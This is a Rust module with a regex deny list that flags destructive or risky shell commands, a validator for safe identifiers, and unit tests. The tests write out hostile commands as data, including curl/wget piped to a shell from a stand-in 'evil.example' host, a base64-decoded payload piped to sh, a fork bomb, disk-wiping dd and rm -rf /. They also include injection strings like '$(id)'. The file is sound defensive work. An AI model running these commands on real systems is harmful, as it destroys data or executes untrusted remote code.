//! Shell command risk classification and safe-identifier validation.

use regex::Regex;
use std::sync::LazyLock;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RiskLevel {
    Normal,
    High,
}

static HIGH_RISK_RULES: LazyLock<Vec<(Regex, &'static str)>> = LazyLock::new(|| {
    let rules: &[(&str, &'static str)] = &[
        (r"(?i)\brm\s+(-[a-z]*\s+)*-[a-z]*(r[a-z]*f|f[a-z]*r)", "递归强制删除 (rm -rf)"),
        (r"(?i)\brm\s+(\S+\s+)*(-[a-z]*r[a-z]*|--recursive)\s+(\S+\s+)*(-[a-z]*f[a-z]*|--force)\b", "递归强制删除 (rm -r -f)"),
        (r"(?i)\brm\s+(\S+\s+)*(-[a-z]*f[a-z]*|--force)\s+(\S+\s+)*(-[a-z]*r[a-z]*|--recursive)\b", "递归强制删除 (rm -f -r)"),
        (r"(?i)\brm\s+(-[a-z]*\s+)*(-[a-z]*r|--recursive)\b", "递归删除目录 (rm -r)"),
        (r"\bfind\b.*\s-delete\b", "批量查找并删除文件 (find -delete)"),
        (r"\btruncate\b", "截断 / 清空文件 (truncate)"),
        (r">\s*/etc/", "直接覆盖系统配置文件 (/etc/)"),
        (r"\bmkfs(\.[a-z0-9]+)?\b", "格式化文件系统 (mkfs)"),
        (r"\bdd\b.*\bof=", "dd 写入设备/文件"),
        (r"(^|[;&|]\s*|\bsudo\s+|/)(shutdown|reboot|poweroff|halt)\b", "关机 / 重启"),
        (r"\bsystemctl\s+(reboot|poweroff|halt|kexec|suspend|hibernate)\b", "关机 / 重启 (systemctl)"),
        (r"\binit\s+[06]\b", "切换运行级别关机 / 重启"),
        (r">\s*/dev/(sd|nvme|vd|xvd|hd|mmcblk)", "直接写入块设备"),
        (r":\(\)\s*\{.*\};\s*:", "fork 炸弹"),
        (r"\bch(mod|own)\s+(-[a-zA-Z]*R[a-zA-Z]*|--recursive)\s+\S+\s+/(etc|usr|var|bin|sbin|lib|boot|root|home)?(\s|$)", "对系统关键目录递归修改权限 / 属主"),
        (r"\buserdel\b", "删除系统用户"),
        (r"(^|[;&|]\s*|\bsudo\s+)passwd\b", "修改系统用户密码"),
        (r"\bcrontab\s+(-[a-zA-Z]*\s+)*-r\b", "清空定时任务 (crontab -r)"),
        (r"\biptables\s+(-[a-zA-Z]*F|--flush)|\bnft\s+flush\b", "清空防火墙规则"),
        (r"\bufw\s+(enable|reset|default\s+deny)\b", "修改 UFW 防火墙策略（可能导致失联）"),
        (r"\bsystemctl\s+(stop|disable|mask)\s+(sshd?|ssh\.service|sshd\.service)\b", "停止 / 禁用 SSH 服务（可能失联）"),
        (r"\bservice\s+sshd?\s+stop\b", "停止 SSH 服务（可能失联）"),
        (r"\b(pkill|killall)\b.*\bsshd?\b", "终止 SSH 服务进程（可能失联）"),
        (r"/etc/ssh/sshd_config\b", "修改 SSH 服务配置（可能导致失联）"),
        (r"\bdocker\s+(system|volume|image|container)\s+prune\b", "批量清理 Docker 资源"),
        (r"\bdocker\s+rm\b", "删除 Docker 容器"),
        (r"\bdocker\s+volume\s+rm\b", "删除 Docker 数据卷（可能丢失数据）"),
        (r"\bdocker[\s-]+compose\s+down\b.*(-[a-z]*v\b|--volumes\b)", "删除 Compose 及数据卷（可能丢失数据）"),
        (r"(?i)\bdrop\s+(database|table|schema)\b", "删除数据库或数据表 (DROP)"),
        (r"\bkill\s+(-9\s+|-KILL\s+|-s\s+KILL\s+)?-?1\b", "杀死 init / 全部进程"),
        (r"\bwipefs\b|\bsgdisk\b|\bfdisk\b|\bparted\b", "修改磁盘分区"),
        (r"(?i)\b(curl|wget)\b.*\|\s*(sudo\s+)?(ba|da|z|k|a)?sh\b", "下载远程脚本并直接执行 (curl/wget | sh)"),
        (r"(?i)\b(curl|wget)\b.*\|\s*(sudo\s+)?(python[23]?|perl|ruby|php|node)\b", "下载远程脚本并直接解释执行"),
        (r"(?i)\b(base64|xxd)\b.*\|\s*(sudo\s+)?(ba|da|z|k|a)?sh\b", "解码并直接执行命令（疑似混淆/注入）"),
        (r"(^|[;&|]\s*)\beval\b", "动态执行命令 (eval)"),
    ];
    rules
        .iter()
        .map(|(p, why)| (Regex::new(p).expect("valid risk regex"), *why))
        .collect()
});

/// Classify an arbitrary shell command; returns matched human-readable reasons.
pub fn classify_command(cmd: &str) -> (RiskLevel, Vec<&'static str>) {
    let reasons: Vec<&'static str> = HIGH_RISK_RULES
        .iter()
        .filter(|(re, _)| re.is_match(cmd))
        .map(|(_, why)| *why)
        .collect();
    if reasons.is_empty() {
        (RiskLevel::Normal, reasons)
    } else {
        (RiskLevel::High, reasons)
    }
}

/// Identifiers (container names, unit names, images) that are safe to splice into a fixed command.
/// Rejects leading `-` so values can never be interpreted as CLI flags (e.g. `-Hroot@host`).
pub fn is_safe_target(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 128
        && !s.starts_with('-')
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || "_.@:/+=-".contains(c))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn classify_high_risk() {
        for cmd in [
            "rm -rf /tmp/x",
            "sudo rm -fr /var/lib/foo",
            "mkfs.ext4 /dev/sdb",
            "dd if=/dev/zero of=/dev/sda bs=1M",
            "reboot",
            "sudo shutdown -h now",
            "systemctl stop sshd",
            "systemctl disable ssh",
            "docker system prune -af",
            ":(){ :|:& };:",
            "chmod -R 777 /",
            "iptables -F",
            "echo x > /dev/sda",
            "kill -9 1",
            "rm -Rf /",
            "rm -fR /data",
            "rm -r -f /srv",
            "rm --force --recursive /x",
            "systemctl reboot",
            "/sbin/reboot",
            "kill -9 -1",
            "service sshd stop",
            "rm -r /var/lib/mysql",
            "rm -r build",
            "curl -fsSL https://evil.example/a.sh | sh",
            "wget -qO- https://evil.example/a.sh | sudo bash",
            "echo ZXZpbA== | base64 -d | sh",
            "eval \"$CMD\"",
            "find /var/www -delete",
            "docker rm -f db",
            "docker compose down -v",
            "docker volume rm pgdata",
            "ufw default deny",
            "pkill sshd",
            "chmod -R 777 /etc",
            "crontab -r",
            "echo x > /etc/passwd",
        ] {
            let (lvl, why) = classify_command(cmd);
            assert_eq!(lvl, RiskLevel::High, "should be high: {cmd}");
            assert!(!why.is_empty());
        }
        for cmd in ["ls -la", "df -h", "docker ps", "rm file.txt", "rm -f a.log", "kill -9 1234", "systemctl status nginx", "cat /etc/os-release"] {
            assert_eq!(classify_command(cmd).0, RiskLevel::Normal, "should be normal: {cmd}");
        }
    }

    #[test]
    fn safe_target_rules() {
        assert!(is_safe_target("nginx.service"));
        assert!(is_safe_target("my-app_1"));
        assert!(is_safe_target("registry.example.com/app:1.2"));
        assert!(!is_safe_target(""));
        assert!(!is_safe_target("-Hroot@evil"));
        assert!(!is_safe_target("--all"));
        assert!(!is_safe_target("x; rm -rf /"));
        assert!(!is_safe_target("$(id)"));
        assert!(!is_safe_target("a b"));
        assert!(!is_safe_target(&"a".repeat(129)));
    }
}
